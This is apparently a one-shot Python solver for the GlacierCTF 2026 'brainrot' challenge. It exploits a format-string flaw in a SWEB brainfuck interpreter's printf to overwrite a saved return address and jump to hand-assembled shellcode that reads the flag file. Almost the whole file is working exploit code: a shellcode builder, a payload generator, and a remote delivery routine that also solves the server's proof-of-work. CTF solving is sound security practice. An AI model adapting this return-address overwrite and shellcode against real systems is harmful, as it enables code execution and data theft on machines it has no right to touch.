#!/usr/bin/env python3
"""GlacierCTF 2026 - brainrot. One-shot solver, challenge data -> flag.

Needs: python3, hashcash (for the remote PoW). qemu-system-x86_64 + the
handout if you want to run it locally instead (`sh handout/run.sh prog`).

How it works, in one paragraph: bf.sweb is a brainfuck interpreter whose
output path is printf(outbuf) with outbuf fully attacker controlled. The
SWEB libc printf has no %n, but its `default:` branch (unknown specifier)
writes a literal '%' and forgets to decrement the buffer counter. Each "%n"
therefore buys a byte of slack past the 256-byte stack buffer. 236 of them
plus 252 literal 'A's puts three chosen bytes exactly on printf's saved
return address, which we repoint at the BF `input` buffer (0x8025a80).
SWEB sets no NX, so the SWEB shellcode parked there opens /usr/flag.
"""
import base64
import re
import socket
import struct
import subprocess
import sys
import time

HOST, PORT = "challs.glacierctf.com", 13370

# absolute addresses in bf.sweb (static non-PIE ELF, p_vaddr 0x8000000)
INPUT = 0x8025A80        # the BF `input` buffer (line 2 of the program file)
CODE = 0x8029AA0         # the BF `code` buffer (line 1)
PATH_OFF, BUF_OFF = 0x80, 0x100
RET_SLOT = 0x1E8         # printf buffer -> saved return address

N = 236                  # unknown specifiers ("%n"), one byte of slack each
FILL = RET_SLOT - N      # 252 literal bytes to walk up to the return slot


def shellcode(path_addr, buf_addr):
    b = b""
    b += b"\x48\xbb" + struct.pack("<Q", path_addr)   # mov rbx, path
    b += b"\xb9\x01\x00\x00\x00"                      # mov ecx, 1  (O_RDONLY)
    b += b"\x31\xd2"                                  # xor edx, edx
    b += b"\xb8\x05\x00\x00\x00"                      # mov eax, 5  (open)
    b += b"\xcd\x80"                                  # int 0x80
    b += b"\x48\x89\xc3"                              # mov rbx, rax (fd)
    b += b"\x48\xb9" + struct.pack("<Q", buf_addr)    # mov rcx, buf
    b += b"\xba\x00\x02\x00\x00"                      # mov edx, 512
    b += b"\xb8\x03\x00\x00\x00"                      # mov eax, 3  (read)
    b += b"\xcd\x80"
    b += b"\x48\x89\xc2"                              # mov rdx, rax (n)
    b += b"\xbb\x01\x00\x00\x00"                      # mov ebx, 1  (stdout)
    b += b"\xb9" + struct.pack("<I", buf_addr % 2**32)  # mov ecx, buf
    b += b"\xb8\x04\x00\x00\x00"                      # mov eax, 4  (write)
    b += b"\xcd\x80"
    b += b"\x31\xdb\xb8\x01\x00\x00\x00\xcd\x80"      # exit(0)
    return b


def input_blob(path=b"/usr/flag\x00"):
    sc = shellcode(INPUT + PATH_OFF, INPUT + BUF_OFF)
    if b"\n" in sc or b"\n" in path:                  # bf.c splits the file on 0x0a
        raise ValueError("newline in payload")
    buf = bytearray(sc)
    buf += b"\x00" * (PATH_OFF - len(buf))
    buf += path
    buf += b"\x00" * (BUF_OFF - len(buf))
    return bytes(buf)


def bf_program():
    """Emit "%n"*N + "A"*FILL + 80 5a 02 into outbuf, using loops so the
    brainfuck source stays under CODE_CAP (4096 characters)."""
    c = []
    c.append(">" + "+" * 0x25)          # cell1 = '%'
    c.append(">" + "+" * 0x6E)          # cell2 = 'n'
    c.append("<<" + "+" * N)            # cell0 = repeat counter
    c.append("[>.>.<<-]")               # print "%n", decrement cell0
    c.append(">>>" + "+" * FILL)        # cell3 = filler counter
    c.append(">" + "+" * 0x41)          # cell4 = 'A'
    c.append("<[>.<-]")                 # print FILL x 'A'
    c.append(">>" + "+" * 0x80 + ".")   # low byte of 0x08025a80
    c.append(">" + "+" * 0x5A + ".")
    c.append(">" + "+" * 0x02 + ".")
    return "".join(c).encode()


def program(path=b"/usr/flag\x00"):
    return bf_program() + b"\n" + input_blob(path)


def solve_remote(prog, timeout=240):
    s = socket.create_connection((HOST, PORT), timeout=30)
    s.settimeout(20)
    banner = b""
    while b"Hashcash token:" not in banner:
        d = s.recv(4096)
        if not d:
            raise RuntimeError("closed before PoW prompt: %r" % banner)
        banner += d
    res = re.search(rb"-r (\S+)", banner).group(1).decode()
    token = subprocess.run(["hashcash", "-mb29", "-r", res],
                           capture_output=True, text=True, timeout=timeout).stdout.strip()
    s.sendall(token.encode() + b"\n")
    buf = b""
    while b"program>" not in buf:
        d = s.recv(4096)
        if not d:
            raise RuntimeError("PoW rejected: %r" % buf)
        buf += d
    s.sendall(base64.b64encode(prog) + b"\n")
    out = b""
    deadline = time.time() + 120
    while time.time() < deadline:
        try:
            d = s.recv(65536)
        except socket.timeout:
            if b"gctf{" in out:
                break
            continue
        if not d:
            break
        out += d
        m = re.search(rb"gctf\{[^}]*\}", out)
        if m:
            return m.group(0).decode()
    return None


if __name__ == "__main__":
    prog = program()
    sys.stderr.write("[*] program %d bytes, format string %d bytes\n"
                     % (len(prog), N * 2 + FILL + 3))
    flag = solve_remote(prog)
    print(flag if flag else "no flag in output")
    sys.exit(0 if flag else 1)